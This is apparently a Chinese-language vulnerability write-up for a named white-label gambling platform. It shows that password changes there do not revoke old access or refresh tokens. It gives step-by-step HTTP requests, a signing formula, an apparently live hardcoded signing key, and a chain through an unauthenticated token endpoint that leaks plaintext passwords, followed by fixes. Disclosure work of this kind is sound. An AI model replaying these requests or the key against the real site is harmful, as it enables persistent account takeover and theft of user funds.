# zzpk 白标平台改密不吊销会话：旧 refresh_token / access_token 继续有效

> 面向：zzpk 系白标博彩/游戏平台（ThinkPHP 6 多租户后端 + Vue3/Vite SPA，tpl23 模板；实测租户 30005 / `666rs8ie.com`）。
> 本文只解决一个问题：**账号本人修改登录口令后，改密前签发的凭据是否失效**。OTP→getTk 的入口细节见 KB `zzpk-game-sso-otp-gettk-refresh-session-takeover`。

## 1. 结论与根因

`POST /api/user/modifyLoginPassword` 修改口令成功（回显「密码已修改，请重新登录」）后：

| 凭据 | 改密后表现 |
|---|---|
| 改密前签发的 `access_token` | 仍可调 `getUserInfo`，返回同一 `user_id` |
| 改密前经 `getTk` 签发的 32 位账号级 `refresh_token` | 仍可经 `POST /api/user/refreshToken` 换出**新的** `access_token`，且自证为同一 `user_id` |

根因判定：token 为服务端无状态/仅按过期时间（TTL）失效的写法，`modifyLoginPassword` 既未清理该用户的 token 记录，也未提升用户级 token 版本号（token_version / 会话表未动）。因此“改密”只改变了下一次登录的凭据，不驱逐任何已发出的会话。

叠加两条已确认缺陷，危害被放大：

1. `POST /api/user/getTk` **未认证**即可凭 `{otp, fp}` 取到该账号的 32 位 refresh_token（并回显 `user_account.phonePwd` 明文口令）——见 KB 1117；
2. 登录/游戏启动时 `postMessage` 使用通配目标外泄会话（finding 63016）。

于是：**任何一次 token 泄露 = 不可撤销的持久接管**，受害者发现异常后改密也无法驱逐攻击者，必须由平台侧主动吊销才会断。

## 2. 前置条件

- 一个自控账号（建议测前现注册一次性账号，测完弃用；本例 user_id 771859）。
- 目标域 HTTPS 可达；`Host` 与 `Front-Host` 均填目标前端域（租户由该头决定）。
- 所有 `POST /api/user/*` 需 `ts`（毫秒）+ `sign`：
  ```
  sign = md5( 按 key 字典序拼 <k1>=<v1>&<k2>=<v2>&... + "key=" + <前端静态签名密钥> )
  ```
  密钥硬编码在前端主 bundle，实测版本为 `LtcpVrVvydHBQqqXipG7kJLgUwwTGyJ7`（随构建可能变化，先 grep bundle 现场确认）。
- 知道该账号当前口令（自控账号天然满足），因为 `modifyLoginPassword` 要 `old_password`。

## 3. 复现步骤（全部针对同一自控账号 C）

### 3.0 注册 C（若已有自控账号可跳过）

```http
POST /api/user/phoneRegister HTTP/1.1
Host: <HOST>
Front-Host: <HOST>
Content-Type: application/json

{"phone":"<PHONE>","phone_prefix":"92","password":"<REDACTED>","password2":"<REDACTED>",
 "captcha_key":"","hadRegister":0,"ts":<ms>,"sign":"<sign>"}
```

```json
{"code":1,"msg":"注册成功"}
```

记下响应的 `access_token`（下文称 **A0**，即“改密前的 access_token”）与 `user_id`（本例 771859）。

### 3.1 取 OTP

```http
POST /api/user/getOneTimeCode HTTP/1.1
Host: <HOST>
Front-Host: <HOST>
Access-Token: <A0>
Content-Type: application/json

{"fingerprint":"<任意字符串，如 i63985c...>","password":"<任意值，实测不参与校验>","type":0,"ts":<ms>,"sign":"<sign>"}
```

```json
{"code":1,"data":{"code":"<32hex OTP>"}}
```

### 3.2 未认证取得该账号的账号级 refresh_token（这就是“改密前签发”的凭据）

```http
POST /api/user/getTk HTTP/1.1
Host: <HOST>
Front-Host: <HOST>
Content-Type: application/json
（无 Access-Token）

{"otp":"<3.1 的 OTP>","fp":"<与 3.1 完全一致的 fingerprint>","ts":<ms>,"sign":"<sign>"}
```

```json
{"token":"<32hex OTP>",
 "refresh_token":"<32hex，记作 R0>",
 "user_account":"{\"phone\":\"<PHONE>\",\"phonePwd\":\"<REDACTED>\"}"}
```

> 记下 **R0**。它和登录接口返回的 64 位 refreshToken 不是同一个东西，但都被 `refreshToken` 接口接受。

### 3.3 账号本人口令改密（关键前提，必须真成功）

```http
POST /api/user/modifyLoginPassword HTTP/1.1
Host: <HOST>
Front-Host: <HOST>
Access-Token: <A0>
Content-Type: application/json

{"old_password":"<REDACTED>","new_password":"<REDACTED>","new_password2":"<REDACTED>","ts":<ms>,"sign":"<sign>"}
```

```json
{"code":1,"msg":"<本地化文案：密码已成功修改，请重新登录>"}
```

### 3.4 【判据 A】改密后旧 access_token 仍有效

```http
POST /api/user/getUserInfo HTTP/1.1
Host: <HOST>
Front-Host: <HOST>
Access-Token: <A0，改密前签发>
Content-Type: application/json

{}
```

```json
{"code":1,"data":{"user_id":771859}}
```

`user_id` 与 C 一致 → 旧 access_token 未被撤销。

### 3.5 【判据 B】改密后旧 refresh_token 仍能换出新会话

```http
POST /api/user/refreshToken HTTP/1.1
Host: <HOST>
Front-Host: <HOST>
Content-Type: application/json
（无 Access-Token）

{"refresh_token":"<R0，改密前签发>","ts":<ms>,"sign":"<sign>"}
```

```json
{"code":1,"data":{"access_token":"<新 32hex>","refresh_token":"<另一 32hex>"}}
```

再用新 `access_token` 打 `getUserInfo`：

```json
{"code":1,"data":{"user_id":771859,"phone":"<PHONE>"}}
```

`user_id` 仍为 C → R0 未被作废，且新会话归属可自证。

### 3.6 阳性对照：证明改密确实生效（避免“改密假成功”误判）

用**新口令**登录：

```http
POST /api/user/phoneLogin HTTP/1.1
Host: <HOST>
Front-Host: <HOST>
Content-Type: application/json

{"phone":"<PHONE>","phone_prefix":"92","password":"<新口令>","ts":<ms>,"sign":"<sign>"}
→ {"code":1}
```

再用新会话重走 3.1→3.2 得到**另一个** refresh_token，它同样可 refresh 且指向同一 `user_id`。这说明服务端已接受新口令，只是没有动旧凭据。

### 3.7 阴性对照

```
POST /api/user/refreshToken {"refresh_token":"00000000000000000000000000000000"} → {"code":3,...}
POST /api/user/getTk        {"otp":"<随机 32hex>", "fp":"..."}               → refresh_token 为空
```

## 4. 判据汇总

| # | 观察点 | 成立判据 |
|---|---|---|
| 1 | 改密 | `modifyLoginPassword` 返回 `code:1`，且随后旧口令登录失败、新口令登录成功 |
| 2 | 旧 access | 改密前签发的 access_token 打 `getUserInfo` 仍 200 且 `user_id` 相同 |
| 3 | 旧 refresh | 改密前签发的 refresh_token 打 `refreshToken` 仍 200 且返回新 access_token |
| 4 | 归属自证 | 用步骤 3 换出的 access_token 打 `getUserInfo`，`user_id` 与受害者一致 |
| 5 | 对照 | 全 0 token → `code:3`；随机 otp → 空 refresh_token |

五条同时成立才判定“改密不撤销会话”；缺第 4 条无法排除“换出的是别的账号”。

## 5. 常见失败原因

1. **改密未真正生效**：旧口令错误、新口令不满足复杂度，接口返回 `code` 非 1；务必做 3.6 阳性对照。
2. **`ts/sign` 错误**：所有接口都返回异常 code 且无 data。检查字典序拼接与 `key=` 后缀，`ts` 为毫秒且与服务器时间偏差不宜过大。
3. **缺 `Front-Host` 或与 `Host` 不一致**：走错租户，`getUserInfo` 返回空或异常。
4. **token 类型拿错**：登录返回 64 位会话 refreshToken，`getTk` 返回 32 位账号级 refresh_token；本条必须用后者来证明“OTP 链路签发的凭据同样不可撤销”。
5. **refresh 成功但 getUserInfo 报 `code:4 / Access-Token expire`**：该租户可能已上线吊销逻辑，或 token 属于别的租户头；换正确 `Front-Host` 复测。
6. **只测注销不测改密**：本条的结论点是改密；注销行为是另一条判据，不要混用结论。

## 6. 影响

- 凭据一旦泄露（未认证 `getTk`、`postMessage` 外泄、剪贴板/Referer、日志、中间设备），即为**持久化接管**：受害者改密、重新登录都无法驱逐攻击者。
- 攻击者可长期读取账户资料/余额/订单，并在需要时用 refresh_token 续期，形成“睡着的后门”。
- 与资金链路（`bindWallet` / `setWithdrawPassword` / `withdraw`）连通时，属资金级风险：可在受害者“已处置完毕”之后再次发起操作。
- 客服/风控的常规处置（提示用户改密）在此平台上无效，会误导事件响应。

## 7. 修复建议

1. `modifyLoginPassword`（及 resetPassword、封禁、注销）成功后，服务端**吊销该用户全部 access_token 与 refresh_token**（删除/标记 token 记录，或自增 `token_version` 并在鉴权时校验）。
2. refresh_token 采用轮换 + 家族失效（reuse detection）：旧 token 被使用即作废整个家族。
3. refresh_token 必须绑定签发时的会话/设备指纹（服务端持有），不能仅凭字符串换新会话。
4. 缩短 access_token TTL，并在敏感操作（提现、改密、绑卡）前要求二次验证。

## 8. 相邻结论（同任务已确认，供串联）

- KB `zzpk-game-sso-otp-gettk-refresh-session-takeover`（finding 1646）：`getTk` 未认证即可取 refresh_token 并回显明文口令 —— 本条是它的“后果放大器”。
- finding 63016：登录阶段 `postMessage` 目标为 `*`，会话可被跨源页面读取 —— 另一条 token 泄露渠道。
- 因此本条不是孤立配置问题，而是“泄露渠道多 + 泄露后不可撤销”的组合风险。